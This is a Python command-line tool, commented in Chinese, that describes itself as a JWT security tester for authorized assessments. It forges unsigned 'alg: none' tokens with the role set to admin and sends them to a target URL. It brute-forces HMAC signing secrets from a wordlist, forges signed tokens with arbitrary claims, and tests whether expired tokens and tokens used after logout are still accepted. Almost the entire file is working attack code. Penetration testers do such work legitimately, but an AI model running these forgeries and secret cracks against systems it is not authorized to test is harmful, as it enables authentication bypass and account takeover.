#!/usr/bin/env python3
"""在授权评估中测试 JWT 令牌安全性的代理。"""

import jwt
import json
import sys
import hmac
import hashlib
import base64
import argparse
import requests
import urllib3
from datetime import datetime, timedelta, timezone
from urllib.parse import urljoin

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)


def decode_jwt(token):
    """不验证签名地解码并展示 JWT 头部和载荷。"""
    parts = token.split(".")
    if len(parts) != 3:
        print("[-] 无效的 JWT 格式（期望 3 个部分）")
        return None, None

    def b64_decode(data):
        padding = 4 - len(data) % 4
        data += "=" * padding
        return base64.urlsafe_b64decode(data)

    header = json.loads(b64_decode(parts[0]))
    payload = json.loads(b64_decode(parts[1]))

    print("[*] JWT 头部（Header）:")
    print(json.dumps(header, indent=2))
    print("\n[*] JWT 载荷（Payload）:")
    print(json.dumps(payload, indent=2))

    if "exp" in payload:
        exp_time = datetime.fromtimestamp(payload["exp"], tz=timezone.utc)
        now = datetime.now(timezone.utc)
        if exp_time < now:
            print(f"\n  [!] 令牌已过期，过期时间: {exp_time.isoformat()}")
        else:
            remaining = exp_time - now
            print(f"\n  [+] 令牌过期时间: {exp_time.isoformat()}（剩余 {remaining}）")
    return header, payload


def test_alg_none(token, target_url=None):
    """测试算法 None 攻击——在没有签名的情况下伪造令牌。"""
    print("\n[*] 正在测试算法 'none' 攻击...")
    parts = token.split(".")
    payload_data = json.loads(base64.urlsafe_b64decode(parts[1] + "=="))
    findings = []

    for alg in ["none", "None", "NONE", "nOnE"]:
        header = base64.urlsafe_b64encode(
            json.dumps({"alg": alg, "typ": "JWT"}).encode()
        ).rstrip(b"=").decode()
        payload_data["role"] = "admin"
        payload_encoded = base64.urlsafe_b64encode(
            json.dumps(payload_data).encode()
        ).rstrip(b"=").decode()
        forged = f"{header}.{payload_encoded}."

        if target_url:
            try:
                resp = requests.get(target_url, headers={"Authorization": f"Bearer {forged}"},
                                    timeout=10, verify=False)
                if resp.status_code == 200:
                    findings.append({
                        "type": "ALG_NONE", "alg_value": alg,
                        "status": resp.status_code, "severity": "CRITICAL",
                    })
                    print(f"  [!] 存在漏洞: alg={alg} 被接受（状态码 {resp.status_code}）")
                else:
                    print(f"  [+] alg={alg} 被拒绝（状态码 {resp.status_code}）")
            except requests.RequestException:
                continue
        else:
            print(f"  [*] 伪造令牌 (alg={alg}): {forged[:80]}...")
    return findings


def test_hmac_brute_force(token, wordlist_path):
    """使用词表暴力破解 HMAC 密钥。"""
    print(f"\n[*] 正在使用 {wordlist_path} 暴力破解 HMAC 密钥...")
    parts = token.split(".")
    header = json.loads(base64.urlsafe_b64decode(parts[0] + "=="))
    alg = header.get("alg", "HS256")

    if alg not in ("HS256", "HS384", "HS512"):
        print(f"  [-] 算法 {alg} 不是基于 HMAC 的算法，跳过")
        return None

    signing_input = f"{parts[0]}.{parts[1]}".encode()
    signature = base64.urlsafe_b64decode(parts[2] + "==")
    hash_func = {"HS256": hashlib.sha256, "HS384": hashlib.sha384, "HS512": hashlib.sha512}[alg]

    try:
        with open(wordlist_path, "r", errors="ignore") as f:
            for i, line in enumerate(f):
                secret = line.strip()
                if not secret:
                    continue
                computed = hmac.new(secret.encode(), signing_input, hash_func).digest()
                if hmac.compare_digest(computed, signature):
                    print(f"  [!] 密钥已找到: '{secret}'（第 {i+1} 次尝试）")
                    return secret
                if (i + 1) % 10000 == 0:
                    print(f"  [*] 已尝试 {i+1} 个密钥...")
    except FileNotFoundError:
        print(f"  [-] 词表未找到: {wordlist_path}")
    print("  [-] 词表中未找到密钥")
    return None


def forge_token(secret, claims, algorithm="HS256"):
    """使用自定义声明创建伪造的 JWT。"""
    print(f"\n[*] 正在伪造包含以下声明的令牌: {claims}")
    if "exp" not in claims:
        claims["exp"] = int((datetime.now(timezone.utc) + timedelta(hours=24)).timestamp())
    token = jwt.encode(claims, secret, algorithm=algorithm)
    print(f"  [+] 伪造令牌: {token[:80]}...")
    return token


def test_expired_token(token, target_url):
    """测试已过期令牌是否仍被接受。"""
    print(f"\n[*] 正在测试已过期令牌的接受情况...")
    parts = token.split(".")
    payload = json.loads(base64.urlsafe_b64decode(parts[1] + "=="))
    if "exp" in payload and payload["exp"] < datetime.now(timezone.utc).timestamp():
        try:
            resp = requests.get(target_url, headers={"Authorization": f"Bearer {token}"},
                                timeout=10, verify=False)
            if resp.status_code == 200:
                print(f"  [!] 存在漏洞: 已过期令牌被接受（状态码 {resp.status_code}）")
                return [{"type": "EXPIRED_TOKEN_ACCEPTED", "severity": "HIGH"}]
            else:
                print(f"  [+] 已过期令牌被拒绝（状态码 {resp.status_code}）")
        except requests.RequestException:
            pass
    else:
        print("  [*] 令牌未过期，跳过测试")
    return []


def test_token_after_logout(token, target_url, logout_url):
    """测试注销后令牌是否仍有效。"""
    print(f"\n[*] 正在测试注销后令牌的有效性...")
    headers = {"Authorization": f"Bearer {token}"}
    try:
        pre = requests.get(target_url, headers=headers, timeout=10, verify=False)
        if pre.status_code != 200:
            print("  [-] 注销前令牌无效，跳过")
            return []
        requests.post(logout_url, headers=headers, timeout=10, verify=False)
        post = requests.get(target_url, headers=headers, timeout=10, verify=False)
        if post.status_code == 200:
            print(f"  [!] 存在漏洞: 注销后令牌仍有效")
            return [{"type": "NO_TOKEN_REVOCATION", "severity": "HIGH"}]
        else:
            print(f"  [+] 注销后令牌已被正确吊销")
    except requests.RequestException:
        pass
    return []


def check_jwks_endpoint(base_url):
    """检查 JWKS 和 OpenID 配置端点。"""
    print(f"\n[*] 正在检查 JWKS/OIDC 端点...")
    endpoints = [
        "/.well-known/jwks.json", "/.well-known/openid-configuration",
        "/oauth/certs", "/auth/keys", "/.well-known/keys",
    ]
    for ep in endpoints:
        url = urljoin(base_url, ep)
        try:
            resp = requests.get(url, timeout=10, verify=False)
            if resp.status_code == 200:
                print(f"  [+] 已发现: {ep}")
                data = resp.json()
                if "keys" in data:
                    for key in data["keys"]:
                        print(f"    Key ID: {key.get('kid', 'N/A')} | 算法: {key.get('alg', 'N/A')}")
        except (requests.RequestException, json.JSONDecodeError):
            continue


def generate_report(findings, output_path):
    """生成 JWT 安全评估报告。"""
    report = {
        "assessment_date": datetime.now().isoformat(),
        "total_findings": len(findings),
        "findings": findings,
    }
    with open(output_path, "w") as fh:
        json.dump(report, fh, indent=2)
    print(f"\n[*] 报告: {output_path} | 发现数: {len(findings)}")


def main():
    parser = argparse.ArgumentParser(description="JWT 令牌安全测试代理")
    parser.add_argument("token", help="要测试的 JWT 令牌")
    parser.add_argument("--target-url", help="用于测试伪造令牌的 URL")
    parser.add_argument("--base-url", help="用于 JWKS 发现的基础 URL")
    parser.add_argument("--wordlist", help="用于 HMAC 暴力破解的词表")
    parser.add_argument("--logout-url", help="用于吊销测试的注销 URL")
    parser.add_argument("--forge-claims", help="要伪造的 JSON 声明（需配合 --secret 使用）")
    parser.add_argument("--secret", help="用于伪造令牌的已知签名密钥")
    parser.add_argument("-o", "--output", default="jwt_report.json")
    args = parser.parse_args()

    print("[*] JWT 令牌安全评估")
    findings = []
    header, payload = decode_jwt(args.token)
    if args.base_url:
        check_jwks_endpoint(args.base_url)
    findings.extend(test_alg_none(args.token, args.target_url))
    if args.wordlist:
        secret = test_hmac_brute_force(args.token, args.wordlist)
        if secret:
            findings.append({"type": "WEAK_HMAC_SECRET", "secret": secret, "severity": "CRITICAL"})
    if args.target_url:
        findings.extend(test_expired_token(args.token, args.target_url))
    if args.target_url and args.logout_url:
        findings.extend(test_token_after_logout(args.token, args.target_url, args.logout_url))
    if args.secret and args.forge_claims:
        claims = json.loads(args.forge_claims)
        forge_token(args.secret, claims)
    generate_report(findings, args.output)


if __name__ == "__main__":
    main()
